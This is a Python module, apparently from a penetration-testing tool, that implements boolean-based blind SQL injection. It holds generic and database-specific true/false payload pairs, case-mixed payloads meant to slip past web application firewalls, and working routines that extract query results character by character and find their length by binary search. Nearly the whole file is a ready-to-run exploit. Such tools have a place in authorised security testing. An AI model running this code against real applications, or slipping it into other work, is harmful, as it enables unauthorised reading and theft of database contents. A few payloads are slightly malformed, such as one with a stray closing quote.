"""Boolean-based blind SQL injection technique."""

from typing import Dict, List, Optional, Generator
from .base import BaseTechnique, TechniqueResult
from ..core.injector import InjectionPoint


class BooleanBlind(BaseTechnique):
    """Boolean-based blind SQL injection detection and exploitation."""

    name = "Boolean-based blind"
    risk_level = 1

    # True/False payload pairs
    PAYLOAD_PAIRS = [
        # Basic AND conditions
        {"true": "' AND '1'='1", "false": "' AND '1'='2"},
        {"true": "' AND 1=1-- -", "false": "' AND 1=2-- -"},
        {"true": '" AND "1"="1', "false": '" AND "1"="2'},
        {"true": '" AND 1=1-- -', "false": '" AND 1=2-- -"},
        {"true": " AND 1=1-- -", "false": " AND 1=2-- -"},

        # OR conditions (more aggressive)
        {"true": "' OR '1'='1", "false": "' AND '1'='2"},
        {"true": "' OR 1=1-- -", "false": "' AND 1=2-- -"},
        {"true": '" OR "1"="1', "false": '" AND "1"="2'},

        # Parenthesis variations
        {"true": ") AND (1=1", "false": ") AND (1=2"},
        {"true": "') AND ('1'='1", "false": "') AND ('1'='2"},
        {"true": "')) AND (('1'='1", "false": "')) AND (('1'='2"},

        # Numeric context
        {"true": " AND 1=1", "false": " AND 1=2"},
        {"true": "-1 OR 1=1", "false": "-1 AND 1=2"},

        # LIKE-based
        {"true": "' AND 'a' LIKE 'a", "false": "' AND 'a' LIKE 'b"},

        # Case variations for WAF bypass
        {"true": "' aNd '1'='1", "false": "' AnD '1'='2"},
    ]

    # DBMS-specific payloads
    DBMS_PAYLOADS = {
        'mysql': [
            {"true": "' AND CONNECTION_ID()=CONNECTION_ID()-- -", "false": "' AND CONNECTION_ID()=0-- -"},
            {"true": "' AND MID('a',1,1)='a'-- -", "false": "' AND MID('a',1,1)='b'-- -"},
        ],
        'postgresql': [
            {"true": "' AND CURRENT_DATABASE()=CURRENT_DATABASE()-- -", "false": "' AND CURRENT_DATABASE()='x'-- -"},
            {"true": "' AND 1::int=1-- -", "false": "' AND 1::int=2-- -"},
        ],
        'mssql': [
            {"true": "' AND @@SERVERNAME=@@SERVERNAME-- -", "false": "' AND @@SERVERNAME='x'-- -"},
            {"true": "' AND DB_NAME()=DB_NAME()-- -", "false": "' AND DB_NAME()='x'-- -"},
        ],
        'oracle': [
            {"true": "' AND ROWNUM=ROWNUM-- -", "false": "' AND ROWNUM=0-- -"},
            {"true": "' AND SYSDATE=SYSDATE-- -", "false": "' AND SYSDATE='01-JAN-00'-- -"},
        ],
        'sqlite': [
            {"true": "' AND TYPEOF(1)='integer'-- -", "false": "' AND TYPEOF(1)='x'-- -"},
        ],
    }

    def get_payloads(self) -> Generator[Dict[str, str], None, None]:
        """Generate boolean payload pairs."""
        # Generic payloads first
        for pair in self.PAYLOAD_PAIRS:
            yield pair

        # DBMS-specific payloads
        if self.target_dbms and self.target_dbms in self.DBMS_PAYLOADS:
            for pair in self.DBMS_PAYLOADS[self.target_dbms]:
                yield pair

    def test(self, point: InjectionPoint) -> Optional[TechniqueResult]:
        """Test for boolean-based blind injection."""
        for payload_pair in self.get_payloads():
            result = self._test_payload_pair(point, payload_pair)
            if result and result.vulnerable:
                return result

        return None

    def _test_payload_pair(self, point: InjectionPoint,
                           payload_pair: Dict[str, str]) -> Optional[TechniqueResult]:
        """Test a single true/false payload pair."""
        true_payload = payload_pair['true']
        false_payload = payload_pair['false']

        # Get true response
        true_resp, true_time = self.make_request(point, true_payload)
        if true_resp is None:
            return None

        # Get false response
        false_resp, false_time = self.make_request(point, false_payload)
        if false_resp is None:
            return None

        # Analyze responses
        analysis = self.response_analyzer.analyze_boolean_response(
            true_resp, false_resp, self.baseline_response
        )

        if analysis['vulnerable']:
            return TechniqueResult(
                vulnerable=True,
                payload=true_payload,
                confidence=self._calculate_confidence(analysis),
                dbms=self._infer_dbms(payload_pair),
                details={
                    'true_payload': true_payload,
                    'false_payload': false_payload,
                    'analysis': analysis
                }
            )

        return None

    def _calculate_confidence(self, analysis: Dict) -> float:
        """Calculate confidence score based on analysis."""
        confidence = 0.0

        if analysis['true_matches_baseline']:
            confidence += 0.3
        if analysis['false_differs_baseline']:
            confidence += 0.3
        if analysis['responses_differ']:
            confidence += 0.3

        # Bonus for strong similarity/difference
        if analysis['similarity_true_base'] > 0.95:
            confidence += 0.05
        if analysis['similarity_false_base'] < 0.7:
            confidence += 0.05

        return min(confidence, 1.0)

    def _infer_dbms(self, payload_pair: Dict[str, str]) -> Optional[str]:
        """Try to infer DBMS from payload."""
        payload = payload_pair['true']

        for dbms, pairs in self.DBMS_PAYLOADS.items():
            for pair in pairs:
                if payload == pair['true']:
                    return dbms

        return None

    def extract_data(self, point: InjectionPoint, query: str,
                     charset: str = None) -> Optional[str]:
        """
        Extract data using boolean-based blind technique.

        This performs character-by-character extraction.
        """
        if charset is None:
            charset = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ_-@."

        result = ""
        position = 1
        max_length = 256

        while position <= max_length:
            found_char = False

            for char in charset:
                # Build comparison payload
                payload = self._build_extraction_payload(query, position, char)
                resp, _ = self.make_request(point, payload)

                if resp and not self.response_analyzer.is_different(resp):
                    result += char
                    found_char = True
                    break

            if not found_char:
                break

            position += 1

        return result if result else None

    def _build_extraction_payload(self, query: str, position: int, char: str) -> str:
        """Build payload to test a character at a position."""
        dbms = self.target_dbms or 'mysql'

        if dbms == 'mysql':
            return f"' AND SUBSTRING(({query}),{position},1)='{char}'-- -"
        elif dbms == 'postgresql':
            return f"' AND SUBSTRING(({query}),{position},1)='{char}'-- -"
        elif dbms == 'mssql':
            return f"' AND SUBSTRING(({query}),{position},1)='{char}'-- -"
        elif dbms == 'oracle':
            return f"' AND SUBSTR(({query}),{position},1)='{char}'-- -"
        elif dbms == 'sqlite':
            return f"' AND SUBSTR(({query}),{position},1)='{char}'-- -"
        else:
            return f"' AND SUBSTRING(({query}),{position},1)='{char}'-- -"

    def get_length(self, point: InjectionPoint, query: str) -> Optional[int]:
        """Get length of query result using binary search."""
        low, high = 1, 256

        while low <= high:
            mid = (low + high) // 2

            # Test if length > mid
            payload = f"' AND LENGTH(({query}))>{mid}-- -"
            resp, _ = self.make_request(point, payload)

            if resp and not self.response_analyzer.is_different(resp):
                low = mid + 1
            else:
                high = mid - 1

        return low if low > 0 else None
